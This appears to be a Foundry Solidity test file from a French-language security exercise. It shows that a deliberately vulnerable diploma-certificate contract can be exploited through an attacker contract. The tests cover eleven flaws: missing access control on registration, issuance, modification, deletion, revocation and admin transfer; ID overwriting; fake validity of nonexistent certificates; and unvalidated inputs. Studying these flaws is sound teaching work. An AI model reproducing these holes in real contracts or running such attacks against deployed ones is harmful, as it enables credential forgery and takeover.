// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {Test} from "forge-std/Test.sol";
import {CertiChain} from "../src/CertiChain_vulnerable.sol";
import {CertiChainAttaquant} from "../src/CertiChain_Attaquant.sol";

/// @title Tests d'exploitation du contrat vulnérable (Étape 2)
/// @notice Tous les tests doivent PASSER pour prouver que chaque faille est exploitable.
contract CertiChainVulnerableTest is Test {
    CertiChain public certichain;
    CertiChainAttaquant public attaquant;

    address public admin = makeAddr("admin");
    address public universite = makeAddr("tekup");
    address public etudiant = makeAddr("karim");
    address public pirate = makeAddr("pirate");

    function setUp() public {
        vm.prank(admin);
        certichain = new CertiChain();

        // L'administrateur enregistre une université légitime et émet un certificat légitime
        vm.prank(admin);
        certichain.enregistrerEtablissement(universite, "TEK-UP University", "Ariana, Tunisie");

        vm.prank(universite);
        certichain.emettreCertificat(
            "CERT-2026-001",
            "Ingenieur Cybersecurite",
            "Karim SELMI",
            etudiant
        );

        // Déploiement du contrat attaquant pointant vers CertiChain vulnérable
        vm.prank(pirate);
        attaquant = new CertiChainAttaquant(address(certichain));
    }

    // F1 : N'importe qui peut s'enregistrer comme établissement accrédité
    function test_F1_AutoEnregistrementFauxEtablissement() public {
        vm.prank(pirate);
        attaquant.attaqueF1_enregistrerFauxEtablissement("Fausse Universite MIT", "Nowhere");

        (string memory nom, , bool estAccredite) = certichain.etablissements(address(attaquant));
        assertEq(nom, "Fausse Universite MIT");
        assertTrue(estAccredite);
    }

    // F2 : N'importe qui peut émettre un certificat sans être accrédité
    function test_F2_EmissionSansAccreditation() public {
        vm.prank(pirate);
        attaquant.attaqueF2_emettreFauxCertificat(
            "FAKE-001",
            "Doctorat en Blockchain",
            "Usurpateur",
            pirate
        );

        (string memory intitule, string memory nomApprenant, address etab, , bool estValide) =
            certichain.verifierCertificat("FAKE-001");

        assertEq(intitule, "Doctorat en Blockchain");
        assertEq(nomApprenant, "Usurpateur");
        assertEq(etab, address(attaquant));
        assertTrue(estValide);
    }

    // F3 : N'importe qui peut modifier un certificat déjà émis
    function test_F3_ModificationCertificatLegitime() public {
        vm.prank(pirate);
        attaquant.attaqueF3_modifierCertificat("CERT-2026-001", "Diplome Falsifie");

        (string memory intitule, , , , bool estValide) =
            certichain.verifierCertificat("CERT-2026-001");

        assertEq(intitule, "Diplome Falsifie");
        assertTrue(estValide);
    }

    // F4 & F10 : N'importe qui peut supprimer un certificat et laisser listeCertificats incohérente
    function test_F4_F10_SuppressionCertificatEtListeIncoherente() public {
        vm.prank(pirate);
        attaquant.attaqueF4_supprimerCertificat("CERT-2026-001");

        (string memory intitule, , address etab, uint dateEmission, bool estValide) =
            certichain.verifierCertificat("CERT-2026-001");

        // Les données sont effacées...
        assertEq(intitule, "");
        assertEq(etab, address(0));
        assertEq(dateEmission, 0);
        // ...pourtant verifierCertificat renvoie estValide == true (F9) !
        assertTrue(estValide);
        // ...et listeCertificats contient toujours l'ID supprimé (F10) !
        assertEq(certichain.listeCertificats(0), "CERT-2026-001");
    }

    // F5 : N'importe qui peut révoquer le certificat d'une autre université
    function test_F5_RevocationNonAutorisee() public {
        vm.prank(pirate);
        attaquant.attaqueF5_revoquerCertificatAutrui("CERT-2026-001", "Sabotage");

        (, , , , bool estValide) = certichain.verifierCertificat("CERT-2026-001");
        assertFalse(estValide);
    }

    // F6 : Écrasement d'un certificat existant par réutilisation de son ID
    function test_F6_EcrasementCertificatParDoublonID() public {
        vm.prank(pirate);
        attaquant.attaqueF6_ecraserCertificatExistant(
            "CERT-2026-001",
            "Faux Master",
            "Pirate",
            pirate
        );

        (string memory intitule, string memory nomApprenant, address etab, , bool estValide) =
            certichain.verifierCertificat("CERT-2026-001");

        assertEq(intitule, "Faux Master");
        assertEq(nomApprenant, "Pirate");
        assertEq(etab, address(attaquant));
        assertTrue(estValide);

        // L'ID est maintenant dupliqué dans listeCertificats
        assertEq(certichain.listeCertificats(0), "CERT-2026-001");
        assertEq(certichain.listeCertificats(1), "CERT-2026-001");
    }

    // F7 : N'importe qui peut désaccréditer une université légitime
    function test_F7_DesaccreditationUniversiteLegitime() public {
        vm.prank(pirate);
        attaquant.attaqueF7_desaccrediterUniversite(universite);

        (, , bool estAccredite) = certichain.etablissements(universite);
        assertFalse(estAccredite);
    }

    // F8 : N'importe qui peut voler le rôle administrateur
    function test_F8_VolAdministration() public {
        assertEq(certichain.administrateur(), admin);

        vm.prank(pirate);
        attaquant.attaqueF8_volerAdministration();

        assertEq(certichain.administrateur(), address(attaquant));
    }

    // F9 : Un certificat qui n'a jamais existé est considéré comme VALIDE
    function test_F9_FauxPositifCertificatInexistant() public view {
        bool estValide = attaquant.attaqueF9_verifierCertificatInexistant("ID-TOTALEMENT-FAUX-999");
        assertTrue(estValide);
    }

    // F11 : Aucune validation des entrées (chaînes vides, address(0))
    function test_F11_EntreesInvalidesAcceptees() public {
        vm.prank(pirate);
        attaquant.attaqueF11_emettreAvecEntreesInvalides();

        (, , address etab, , bool estValide) = certichain.verifierCertificat("");
        assertEq(etab, address(attaquant));
        assertTrue(estValide);
    }
}
